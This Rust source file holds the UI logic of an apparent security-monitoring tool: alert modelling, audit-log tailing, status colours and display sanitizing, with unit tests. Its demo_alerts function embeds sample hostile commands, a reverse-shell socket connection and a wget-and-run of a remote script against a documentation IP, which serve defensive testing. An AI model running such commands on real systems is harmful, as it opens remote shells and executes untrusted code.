//! Tauri-independent UI logic: alert model, audit-log tailing, status colour,
//! and display sanitizing. Kept free of `tauri` so it is easy to unit test.
//!
//! INTEGRATION POINT (grabe-logger): `LogLine` below is the UI's assumption of one
//! audit-log JSONL line. When `grabe-logger` defines `LogEntry`, replace `LogLine`
//! with it (or make the logger's shape match this one).

use grabe_events::{AlertLevel, ClassifiedEvent, Decision, EventKind, RawEvent, ThreatTags};
use serde::{Deserialize, Serialize};
use std::fs::File;
use std::io::{Read, Seek, SeekFrom};
use std::path::{Path, PathBuf};
use std::time::SystemTime;

/// Tray / header colour.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Status {
    Green,
    Yellow,
    Red,
}

/// One alert as shown in the UI. All strings are already sanitized for display.
#[derive(Debug, Clone, Serialize)]
pub struct Alert {
    /// UI-local sequence number (stable within this process; used for UI actions).
    pub key: u64,
    /// Daemon event id (what `grabe allow <event-id>` expects).
    pub id: u64,
    pub timestamp: Option<String>,
    pub decision: Decision,
    pub score: f32,
    pub tags: Vec<String>,
    pub pid: u32,
    pub exe_path: String,
    pub cmdline: String,
    pub cwd: String,
    pub truncated: bool,
    pub acknowledged: bool,
}

impl Alert {
    /// Alert/Block pop the window and notify; Detonate only turns the tray yellow.
    pub fn is_severe(&self) -> bool {
        matches!(self.decision, Decision::Alert(_) | Decision::Block)
    }
}

/// Red if any unacknowledged Alert/Block; yellow for unacknowledged Detonate or an
/// unreadable log source; otherwise green.
pub fn status_from(alerts: &[Alert], source_ok: bool) -> Status {
    let open = || alerts.iter().filter(|a| !a.acknowledged);
    if open().any(|a| a.is_severe()) {
        Status::Red
    } else if open().any(|a| a.decision == Decision::Detonate) || !source_ok {
        Status::Yellow
    } else {
        Status::Green
    }
}

pub fn status_text(status: Status, alerts: &[Alert], source_ok: bool) -> String {
    let open = alerts.iter().filter(|a| !a.acknowledged).count();
    match status {
        Status::Red => format!("grabe: {open} open alert(s)"),
        Status::Yellow if !source_ok => "grabe: audit log not readable".to_string(),
        Status::Yellow => format!("grabe: {open} event(s) under review"),
        Status::Green => "grabe: no open alerts".to_string(),
    }
}

/// Make attacker-controlled text safe to show: control characters and Unicode bidi
/// overrides (which can visually reorder a command) become U+FFFD, newlines become
/// `⏎`, and the result is capped at `max_chars`.
pub fn display_safe(s: &str, max_chars: usize) -> String {
    let mut out = String::new();
    for (n, c) in s.chars().enumerate() {
        if n >= max_chars {
            out.push('…');
            break;
        }
        out.push(match c {
            '\n' => '⏎',
            '\t' => ' ',
            '\u{200E}' | '\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}' => {
                '\u{FFFD}'
            }
            c if c.is_control() => '\u{FFFD}',
            c => c,
        });
    }
    out
}

pub fn alert_from(ev: &ClassifiedEvent, decision: Decision, timestamp: Option<String>) -> Alert {
    let e = &ev.event;
    Alert {
        key: 0, // assigned on ingest
        id: ev.id,
        timestamp,
        decision,
        score: ev.score,
        tags: ev.tags.iter_names().map(|(n, _)| n.to_string()).collect(),
        pid: e.pid,
        exe_path: display_safe(&e.exe_path, 512),
        cmdline: display_safe(&e.cmdline, 2000),
        cwd: display_safe(&e.cwd, 512),
        truncated: !e.flags().is_empty(),
        acknowledged: false,
    }
}

/// Assumed audit-log line shape; unknown fields (e.g. an HMAC) are ignored.
#[derive(Deserialize)]
struct LogLine {
    #[serde(default)]
    timestamp: Option<serde_json::Value>,
    event: ClassifiedEvent,
    decision: Decision,
}

/// `Ok(None)` for events that need no UI (`Allow`); `Err` for malformed lines.
pub fn parse_line(line: &str) -> Result<Option<Alert>, serde_json::Error> {
    let l: LogLine = serde_json::from_str(line)?;
    if l.decision == Decision::Allow {
        return Ok(None);
    }
    let ts = l.timestamp.map(|v| {
        v.as_str()
            .map(str::to_owned)
            .unwrap_or_else(|| v.to_string())
    });
    Ok(Some(alert_from(&l.event, l.decision, ts)))
}

/// Where the daemon writes audit logs by default (override with `GRABE_LOG_DIR`
/// or `--log-dir`). INTEGRATION POINT (grabe-logger): keep in sync with its default.
pub fn resolve_log_dir() -> PathBuf {
    match std::env::var_os("GRABE_LOG_DIR") {
        Some(d) => d.into(),
        None => default_log_dir(),
    }
}

#[cfg(windows)]
fn default_log_dir() -> PathBuf {
    let base = std::env::var_os("PROGRAMDATA")
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from(r"C:\ProgramData"));
    base.join("grabe").join("logs")
}

#[cfg(not(windows))]
fn default_log_dir() -> PathBuf {
    PathBuf::from("/var/log/grabe")
}

fn newest_jsonl(dir: &Path) -> std::io::Result<Option<PathBuf>> {
    let mut best: Option<(SystemTime, PathBuf)> = None;
    for entry in std::fs::read_dir(dir)? {
        let Ok(entry) = entry else { continue };
        let path = entry.path();
        if path.extension().and_then(|e| e.to_str()) != Some("jsonl") {
            continue;
        }
        let Ok(modified) = entry.metadata().and_then(|m| m.modified()) else {
            continue;
        };
        if best
            .as_ref()
            .is_none_or(|(t, p)| (modified, &path) > (*t, p))
        {
            best = Some((modified, path));
        }
    }
    Ok(best.map(|(_, p)| p))
}

/// Follows the newest `*.jsonl` file in a directory (the logger rotates by size/day).
/// History is not replayed: on start it begins at the end of the current file.
pub struct LogTailer {
    dir: PathBuf,
    current: Option<PathBuf>,
    offset: u64,
    first_poll: bool,
    pub malformed: u64,
}

const MAX_READ_PER_POLL: u64 = 1 << 20;

impl LogTailer {
    pub fn new(dir: PathBuf) -> Self {
        Self {
            dir,
            current: None,
            offset: 0,
            first_poll: true,
            malformed: 0,
        }
    }

    /// Returns new alerts and whether the log directory is readable.
    pub fn poll(&mut self) -> (Vec<Alert>, bool) {
        let newest = match newest_jsonl(&self.dir) {
            Ok(n) => n,
            Err(_) => return (Vec::new(), false),
        };
        let Some(newest) = newest else {
            self.first_poll = false;
            return (Vec::new(), true);
        };

        if self.current.as_deref() != Some(newest.as_path()) {
            let len = std::fs::metadata(&newest).map(|m| m.len()).unwrap_or(0);
            // Existing file at startup: skip history. New/rotated file: read from 0.
            self.offset = if self.first_poll { len } else { 0 };
            self.current = Some(newest.clone());
        }
        self.first_poll = false;

        let Ok(mut f) = File::open(&newest) else {
            return (Vec::new(), true);
        };
        let len = f.metadata().map(|m| m.len()).unwrap_or(0);
        if len < self.offset {
            self.offset = 0; // truncated
        }
        if f.seek(SeekFrom::Start(self.offset)).is_err() {
            return (Vec::new(), true);
        }
        let mut buf = Vec::new();
        if f.take(MAX_READ_PER_POLL).read_to_end(&mut buf).is_err() {
            return (Vec::new(), true);
        }
        // Only consume complete lines; a partial last line is re-read next poll.
        let Some(last_nl) = buf.iter().rposition(|&b| b == b'\n') else {
            return (Vec::new(), true);
        };
        self.offset += (last_nl + 1) as u64;

        let mut alerts = Vec::new();
        for raw in buf[..last_nl].split(|&b| b == b'\n') {
            let line = String::from_utf8_lossy(raw);
            let line = line.trim();
            if line.is_empty() {
                continue;
            }
            match parse_line(line) {
                Ok(Some(a)) => alerts.push(a),
                Ok(None) => {}
                Err(_) => self.malformed += 1,
            }
        }
        (alerts, true)
    }
}

/// Fake alerts for `--demo` (try the UI before the daemon exists).
pub fn demo_alerts(n: usize) -> Alert {
    let samples: [(&str, ThreatTags, f32, Decision); 3] = [
        (
            "python3 -c \"import socket; s=socket.socket(); s.connect(('203.0.113.9',4444))\"",
            ThreatTags::REVERSE_SHELL | ThreatTags::OBFUSCATED,
            0.97,
            Decision::Alert(AlertLevel::High),
        ),
        (
            "chmod +x /tmp/.x",
            ThreatTags::MULTI_STAGE,
            0.45,
            Decision::Detonate,
        ),
        (
            "wget http://203.0.113.9/a.sh && sh a.sh",
            ThreatTags::DOWNLOAD_EXEC,
            0.88,
            Decision::Alert(AlertLevel::High),
        ),
    ];
    let (cmd, tags, score, decision) = samples[n % samples.len()];
    let mut raw = RawEvent::new(4242, 4200, 1000, 0, EventKind::ProcessSpawn);
    raw.set_exe_path("/opt/tor-browser/Browser/firefox");
    raw.set_cmdline(cmd);
    raw.set_cwd("/home/user");
    let mut ev = ClassifiedEvent::new(1000 + n as u64, raw);
    ev.bump(score, tags);
    alert_from(&ev, decision, Some("demo".to_string()))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    fn line(id: u64, cmd: &str, decision: Decision) -> String {
        let mut raw = RawEvent::new(1, 0, 0, 0, EventKind::ProcessSpawn);
        raw.set_cmdline(cmd);
        let mut ev = ClassifiedEvent::new(id, raw);
        ev.bump(0.9, ThreatTags::RECON);
        let mut v = serde_json::json!({ "timestamp": "2026-11-03T10:00:00Z", "hmac": "abc" });
        v["event"] = serde_json::to_value(&ev).unwrap();
        v["decision"] = serde_json::to_value(decision).unwrap();
        v.to_string()
    }

    #[test]
    fn parse_skips_allow_and_reports_malformed() {
        assert!(
            parse_line(&line(1, "id", Decision::Allow))
                .unwrap()
                .is_none()
        );
        let a = parse_line(&line(2, "id", Decision::Alert(AlertLevel::High)))
            .unwrap()
            .unwrap();
        assert_eq!(a.id, 2);
        assert_eq!(a.tags, vec!["RECON".to_string()]);
        assert_eq!(a.timestamp.as_deref(), Some("2026-11-03T10:00:00Z"));
        assert!(parse_line("{not json").is_err());
    }

    #[test]
    fn sanitizes_hostile_text() {
        let s = display_safe("echo \u{202E}evil\x1b[31m\nnext", 100);
        assert!(!s.contains('\u{202E}') && !s.contains('\x1b') && !s.contains('\n'));
        assert!(s.contains('⏎'));
        assert_eq!(display_safe("abcdef", 3), "abc…");
    }

    #[test]
    fn status_rules() {
        let mut a = demo_alerts(0); // Alert
        let mut d = demo_alerts(1); // Detonate
        assert_eq!(status_from(&[], true), Status::Green);
        assert_eq!(status_from(&[], false), Status::Yellow);
        assert_eq!(status_from(&[d.clone()], true), Status::Yellow);
        assert_eq!(status_from(&[a.clone(), d.clone()], true), Status::Red);
        a.acknowledged = true;
        assert_eq!(status_from(&[a.clone(), d.clone()], true), Status::Yellow);
        d.acknowledged = true;
        assert_eq!(status_from(&[a, d], true), Status::Green);
    }

    #[test]
    fn tailer_skips_history_then_follows_and_handles_partial_lines() {
        let dir = tempfile::tempdir().unwrap();
        let p = dir.path().join("a.jsonl");
        std::fs::write(
            &p,
            format!("{}\n", line(1, "old", Decision::Alert(AlertLevel::High))),
        )
        .unwrap();

        let mut t = LogTailer::new(dir.path().to_path_buf());
        let (got, ok) = t.poll();
        assert!(ok && got.is_empty(), "history must not replay");

        let mut f = std::fs::OpenOptions::new().append(true).open(&p).unwrap();
        let l2 = line(2, "new", Decision::Alert(AlertLevel::High));
        write!(
            f,
            "{}\n{}",
            l2,
            &line(3, "partial", Decision::Alert(AlertLevel::High))[..10]
        )
        .unwrap();
        let (got, _) = t.poll();
        assert_eq!(got.len(), 1);
        assert_eq!(got[0].id, 2);

        // finish the partial line
        let rest = &line(3, "partial", Decision::Alert(AlertLevel::High))[10..];
        writeln!(f, "{rest}").unwrap();
        writeln!(f, "garbage").unwrap();
        let (got, _) = t.poll();
        assert_eq!(got.len(), 1);
        assert_eq!(got[0].id, 3);
        assert_eq!(t.malformed, 1);
    }

    #[test]
    fn tailer_follows_rotation_from_zero_and_reports_missing_dir() {
        let dir = tempfile::tempdir().unwrap();
        let mut t = LogTailer::new(dir.path().to_path_buf());
        let (got, ok) = t.poll();
        assert!(ok && got.is_empty()); // empty dir is fine

        // file appears after startup -> read from the beginning
        std::fs::write(
            dir.path().join("a.jsonl"),
            format!("{}\n", line(1, "x", Decision::Alert(AlertLevel::High))),
        )
        .unwrap();
        assert_eq!(t.poll().0.len(), 1);

        // rotation: a newer file takes over
        std::thread::sleep(std::time::Duration::from_millis(1100));
        std::fs::write(
            dir.path().join("b.jsonl"),
            format!("{}\n", line(9, "y", Decision::Detonate)),
        )
        .unwrap();
        let (got, _) = t.poll();
        assert_eq!(got.len(), 1);
        assert_eq!(got[0].id, 9);

        let mut gone = LogTailer::new(dir.path().join("missing"));
        assert!(!gone.poll().1);
    }
}
